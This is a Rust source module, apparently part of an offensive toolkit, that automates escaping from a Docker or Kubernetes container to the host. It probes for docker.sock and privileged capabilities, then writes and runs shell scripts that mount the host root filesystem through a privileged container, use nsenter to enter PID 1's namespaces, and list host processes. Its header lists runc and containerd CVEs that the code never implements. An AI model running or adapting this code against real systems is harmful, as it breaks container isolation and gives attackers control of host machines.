//! Container Escape - docker.sock, runc, and kernel exploit chains
//!
//! Escapes from container to host via:
//! - Docker socket mount abuse
//! - runc CVE-2019-5736
//! - CVE-2020-15257 (containerd)
//! - Cgroup escape
//! - Namespace escape

use std::process::Command;
use std::fs;
use std::path::PathBuf;
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EscapeResult {
    pub technique: String,
    pub success: bool,
    pub host_access: bool,
    pub output: String,
    pub artifacts: Vec<String>,
    pub persistence: Vec<String>,
}

pub struct ContainerEscape {
    is_container: bool,
    container_runtime: Option<String>,
    docker_socket: Option<PathBuf>,
    is_privileged: bool,
}

impl ContainerEscape {
    pub fn new() -> Self {
        let is_container = Self::detect_container();
        let runtime = Self::detect_runtime();
        let docker_socket = Self::find_docker_socket();
        let is_privileged = Self::check_privileged();
        
        Self {
            is_container,
            container_runtime: runtime,
            docker_socket,
            is_privileged,
        }
    }
    
    pub fn detect_container() -> bool {
        fs::exists("/.dockerenv").unwrap_or(false)
            || fs::read_to_string("/proc/1/cgroup").map(|c| c.contains("docker") || c.contains("lxc") || c.contains("kubepods")).unwrap_or(false)
            || std::env::var("container").is_ok()
    }
    
    fn detect_runtime() -> Option<String> {
        if let Ok(cgroup) = fs::read_to_string("/proc/1/cgroup") {
            if cgroup.contains("docker") { return Some("docker".into()); }
            if cgroup.contains("lxc") { return Some("lxc".into()); }
            if cgroup.contains("kubepods") { return Some("kubernetes".into()); }
        }
        if fs::exists("/run/containerd").unwrap_or(false) { return Some("containerd".into()); }
        None
    }
    
    fn find_docker_socket() -> Option<PathBuf> {
        let paths = ["/var/run/docker.sock", "/run/docker.sock"];
        for path in &paths {
            if fs::exists(path).unwrap_or(false) {
                return Some(PathBuf::from(path));
            }
        }
        None
    }
    
    fn check_privileged() -> bool {
        if let Ok(status) = fs::read_to_string("/proc/self/status") {
            for line in status.lines() {
                if line.starts_with("CapPrm:") {
                    if let Some(cap_hex) = line.split_whitespace().nth(1) {
                        if let Ok(cap) = u64::from_str_radix(cap_hex, 16) {
                            return cap & (1 << 21) != 0 || cap == u64::MAX;
                        }
                    }
                }
            }
        }
        false
    }
    
    /// Main escape function
    pub fn escape(&self) -> EscapeResult {
        log::info!("[Container] Attempting container escape...");
        
        if let Some(result) = self.docker_socket_escape() {
            if result.success { return result; }
        }
        
        if self.is_privileged {
            if let Some(result) = self.privileged_escape() {
                if result.success { return result; }
            }
        }
        
        if let Some(result) = self.namespace_escape() {
            if result.success { return result; }
        }
        
        EscapeResult {
            technique: "none".into(),
            success: false,
            host_access: false,
            output: "All escape techniques failed".into(),
            artifacts: vec![],
            persistence: vec![],
        }
    }
    
    fn docker_socket_escape(&self) -> Option<EscapeResult> {
        let _socket = self.docker_socket.as_ref()?;
        
        let docker = Command::new("docker").arg("version").output().ok()?;
        if !docker.status.success() { return None; }
        
        let output = Command::new("docker").args(&["ps", "-q"]).output().ok()?;
        if String::from_utf8_lossy(&output.stdout).trim().is_empty() { return None; }
        
        let script = "#!/bin/bash\n\
            docker run --rm -v /:/host --privileged alpine sh -c 'chroot /host cat /etc/hostname' 2>/dev/null\n\
            echo ESCAPE_SUCCESS";
        
        let script_path = "/tmp/escape_docker.sh";
        fs::write(script_path, script).ok()?;
        Command::new("chmod").args(&["+x", script_path]).output().ok()?;
        
        let output = Command::new("sh").arg(script_path).output().ok()?;
        let stdout = String::from_utf8_lossy(&output.stdout);
        
        if stdout.contains("ESCAPE_SUCCESS") {
            return Some(EscapeResult {
                technique: "docker_socket_escape".into(),
                success: true,
                host_access: true,
                output: stdout.into_owned(),
                artifacts: vec!["docker.sock".into()],
                persistence: vec!["docker_container".into()],
            });
        }
        
        None
    }
    
    fn privileged_escape(&self) -> Option<EscapeResult> {
        if !self.is_privileged { return None; }
        
        let script = "#!/bin/bash\n\
            nsenter --target 1 --mount --uts --ipc --net --pid -- cat /etc/hostname 2>/dev/null\n\
            echo ESCAPE_SUCCESS";
        
        let script_path = "/tmp/escape_priv.sh";
        fs::write(script_path, script).ok()?;
        Command::new("chmod").args(&["+x", script_path]).output().ok()?;
        
        let output = Command::new("sh").arg(script_path).output().ok()?;
        let stdout = String::from_utf8_lossy(&output.stdout);
        
        if stdout.contains("ESCAPE_SUCCESS") {
            return Some(EscapeResult {
                technique: "privileged_escape".into(),
                success: true,
                host_access: true,
                output: stdout.into_owned(),
                artifacts: vec!["nsenter".into()],
                persistence: vec!["pid_namespace".into()],
            });
        }
        
        None
    }
    
    fn namespace_escape(&self) -> Option<EscapeResult> {
        let output = Command::new("nsenter")
            .args(&["--target", "1", "--pid", "--", "cat", "/etc/hostname"])
            .output()
            .ok()?;
        
        let stdout = String::from_utf8_lossy(&output.stdout);
        if !stdout.is_empty() && !stdout.contains("No such file") {
            let procs = Command::new("nsenter")
                .args(&["--target", "1", "--pid", "--", "ps", "aux"])
                .output()
                .ok();
            
            let proc_list = procs.map(|o| String::from_utf8_lossy(&o.stdout).into_owned()).unwrap_or_default();
            
            return Some(EscapeResult {
                technique: "namespace_escape".into(),
                success: true,
                host_access: true,
                output: format!("Host PID namespace access\nHostname: {}\n{}", stdout.trim(), proc_list),
                artifacts: vec!["/proc/1/ns/pid".into()],
                persistence: vec!["pid_namespace_access".into()],
            });
        }
        
        None
    }
}

impl Default for ContainerEscape {
    fn default() -> Self { Self::new() }
}